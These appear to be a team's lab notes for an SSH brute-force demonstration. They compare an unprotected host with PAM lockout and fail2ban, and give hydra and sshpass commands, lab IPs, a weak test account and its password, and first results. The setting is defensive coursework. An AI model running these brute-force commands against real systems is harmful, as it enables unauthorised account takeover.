# P2 Attack Notes (fill during demo)

## Environment
- TARGET_IP (P1 Tailscale): 100.66.147.38
- BACKEND_URL (P3): pending
- X-API-Key: (DO NOT COMMIT REAL KEY) pending
- My attacker IP (Tailscale): 100.111.216.88
- Test user: utilisateur_faible / soleil1
- Wordlist: ~/bruteforce-lab/wordlist.txt (101 lines, includes soleil1)

## Commands
```bash
# connectivity
tailscale ping 100.66.147.38
ssh -o ConnectTimeout=8 utilisateur_faible@100.66.147.38

# sanity check
sshpass -p 'soleil1' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=8 utilisateur_faible@100.66.147.38 'whoami'
hydra -l utilisateur_faible -p soleil1 -t 4 ssh://100.66.147.38

# Scenario A (unprotected)
time hydra -l utilisateur_faible -P ~/bruteforce-lab/wordlist.txt -t 4 ssh://100.66.147.38

# Scenario B1 (PAM lockout only) / B2 (PAM+fail2ban)
time hydra -l utilisateur_faible -P ~/bruteforce-lab/wordlist.txt -t 4 ssh://100.66.147.38
```

## Results
| | A: unprotected | B1: PAM lockout | B2: PAM + fail2ban |
|---|---|---|---|
| Attempts before stop | 101 (password found at end of wordlist) | | |
| Time to stop | real 101.35s (user 0.35s, sys 0.30s) | | |
| Password found | yes (`soleil1`) | | |
| Attacker IP banned | no | | |
| Screenshot file | (save Scenario A terminal output) | | |

## Evidence checklist
- [x] Scenario A run completed (hydra found `utilisateur_faible` / `soleil1` on 100.66.147.38)
- [ ] hydra output screenshot (A shows password found)
- [ ] P1 exported `logs/auth_scenario_A.log`
- [ ] P1 reset state and confirmed B1 ready (PAM only, fail2ban off)
- [ ] hydra output screenshot (B1 locked)
- [ ] P1 `faillock --user utilisateur_faible` output (B1)
- [ ] P1 reset state and confirmed B2 ready (PAM+fail2ban)
- [ ] hydra output screenshot (B2 timeout/ban)
- [ ] P1 `fail2ban-client status sshd` output (B2)
- [ ] P1 exported `logs/auth_scenario_B.log`
- [ ] Dashboard screenshot showing attack -> protected

## Notes
- Earlier A attempts were invalid (PAM faillock still active / password not set / fail2ban banned attacker IP). Discarded; valid A is the 2026-12-16 run above.
- Connection goes over Tailscale DERP relay (higher latency), so attempts/min are lower than LAN.
